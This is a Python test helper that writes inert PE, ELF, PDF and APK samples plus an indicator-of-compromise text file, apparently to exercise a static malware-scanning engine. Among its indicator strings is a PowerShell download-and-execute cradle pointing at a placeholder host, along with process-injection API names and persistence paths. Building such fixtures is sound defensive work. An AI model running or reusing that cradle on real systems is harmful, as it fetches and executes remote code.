"""Builds small, inert sample files (never executed) for tests and manual runs.

Run:  python tests/sample_factory.py      -> writes ./samples
The PE/ELF/PDF/APK files are structurally valid but contain only inert strings.
The APK is a synthetic ZIP with the APK layout, not an installable app.
"""
import struct
import sys
import zipfile
from pathlib import Path

MARKER = b"STATIC_ENGINE_TEST_MARKER_7F3A9C"


def build_pe() -> bytes:
    dos = bytearray(64)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 64)
    coff = struct.pack("<HHIIIHH", 0x014C, 1, 0x5F000000, 0, 0, 224, 0x0102)
    optional = struct.pack(
        "<HBB" + "I" * 9 + "H" * 6 + "I" * 4 + "HH" + "I" * 6,
        0x10B, 1, 0,
        0x200, 0, 0, 0x1000, 0x1000, 0, 0x400000, 0x1000, 0x200,
        4, 0, 0, 0, 4, 0,
        0, 0x2000, 0x200, 0,
        3, 0,
        0x100000, 0x1000, 0x100000, 0x1000, 0, 16,
    )
    optional += b"\x00" * 128
    section_header = struct.pack("<8sIIIIIIHHI", b".text", 0x200, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020)
    headers = (bytes(dos) + b"PE\x00\x00" + coff + optional + section_header).ljust(0x200, b"\x00")
    code = bytes.fromhex("31c0c3")  # xor eax,eax ; ret  (never run)
    blob = b"\x00".join([MARKER, b"http://example.com/payload.bin", b"VirtualAllocEx",
                         b"WriteProcessMemory", b"CreateRemoteThread"]) + b"\x00"
    section = (code + b"\x00" + blob).ljust(0x200, b"\x00")
    assert len(section) == 0x200
    return headers + section


def build_elf() -> bytes:
    code = bytes.fromhex("b83c00000031ff0f05")  # exit(0) stub (never run)
    blob = b"\x00".join([MARKER, b"stratum+tcp://pool.example.invalid:3333",
                         b"/etc/cron.d/test", b"/etc/ld.so.preload"]) + b"\x00"
    body = code + blob
    shstrtab = b"\x00.shstrtab\x00"
    shstr_off = 64 + 56 + len(body)
    shoff = shstr_off + len(shstrtab)
    entry = 0x400000 + 64 + 56
    ehdr = struct.pack("<16sHHIQQQIHHHHHH", b"\x7fELF\x02\x01\x01" + b"\x00" * 9,
                       2, 0x3E, 1, entry, 64, shoff, 0, 64, 56, 1, 64, 2, 1)
    phdr = struct.pack("<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, shstr_off, shstr_off, 0x1000)
    null_section = b"\x00" * 64
    shstr_header = struct.pack("<IIQQQQIIQQ", 1, 3, 0, 0, shstr_off, len(shstrtab), 0, 0, 1, 0)
    return ehdr + phdr + body + shstrtab + null_section + shstr_header


def build_pdf() -> bytes:
    objects = [
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>",
        b"<< /Title (Static Engine Test) /Producer (sample_factory) >>",
        b"<< /S /JavaScript /JS (app.alert(\"static-engine-test\");) >>",
        b"<< /Type /Action /S /URI /URI (http://example.com/pdf-test) >>",
    ]
    out = bytearray(b"%PDF-1.4\n")
    offsets = []
    for number, body in enumerate(objects, start=1):
        offsets.append(len(out))
        out += f"{number} 0 obj\n".encode() + body + b"\nendobj\n"
    xref_pos = len(out)
    out += f"xref\n0 {len(objects) + 1}\n".encode() + b"0000000000 65535 f \n"
    for offset in offsets:
        out += f"{offset:010d} 00000 n \n".encode()
    out += (f"trailer\n<< /Size {len(objects) + 1} /Root 1 0 R /Info 4 0 R >>\n"
            f"startxref\n{xref_pos}\n%%EOF\n").encode()
    return bytes(out)


def build_apk(dest: Path) -> None:
    manifest = (
        '<manifest package="test.static.sample">'
        '<uses-permission android:name="android.permission.SEND_SMS"/>'
        '<uses-permission android:name="android.permission.READ_SMS"/>'
        '<uses-permission android:name="android.permission.INTERNET"/>'
        "</manifest>"
    ).encode("utf-16-le")
    dex = (b"dex\n035\x00" + b"\x00" * 32 + b"Landroid/telephony/SmsManager;\x00sendTextMessage\x00"
           b"Ldalvik/system/DexClassLoader;\x00http://example.invalid/c2\x00")
    with zipfile.ZipFile(dest, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("AndroidManifest.xml", manifest)
        zf.writestr("classes.dex", dex)
        zf.writestr("META-INF/CERT.RSA", b"synthetic-signature-block")
        zf.writestr("lib/arm64-v8a/libtest.so", b"\x7fELF-synthetic")


IOC_TEXT = (
    "STATIC_ENGINE_TEST_MARKER_7F3A9C\n"
    "Contact: analyst@example.com\n"
    "Beacon URL: http://example.com/gate.php\n"
    "Server IP: 203.0.113.45\n"
    "Registry: HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n"
    "Drop path: C:\\Users\\Public\\payload_test.exe\n"
    "Command: powershell.exe -NoProfile -EncodedCommand AAAA\n"
    "Cradle: (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1') | Invoke-Expression\n"
)


def build_all(out_dir) -> dict:
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    paths = {
        "pe": out / "sample_pe.exe",
        "elf": out / "sample_elf.elf",
        "pdf": out / "sample_js.pdf",
        "apk": out / "sample_synthetic.apk",
        "text": out / "sample_iocs.txt",
        "clean": out / "sample_clean.txt",
    }
    paths["pe"].write_bytes(build_pe())
    paths["elf"].write_bytes(build_elf())
    paths["pdf"].write_bytes(build_pdf())
    build_apk(paths["apk"])
    paths["text"].write_bytes(IOC_TEXT.encode("utf-8"))
    paths["clean"].write_bytes(b"hello world, this file is benign.\n")
    return paths


if __name__ == "__main__":
    target = Path(__file__).resolve().parent.parent / "samples"
    for kind, path in build_all(target).items():
        print(f"{kind:6s} -> {path} ({path.stat().st_size} bytes)")
    sys.exit(0)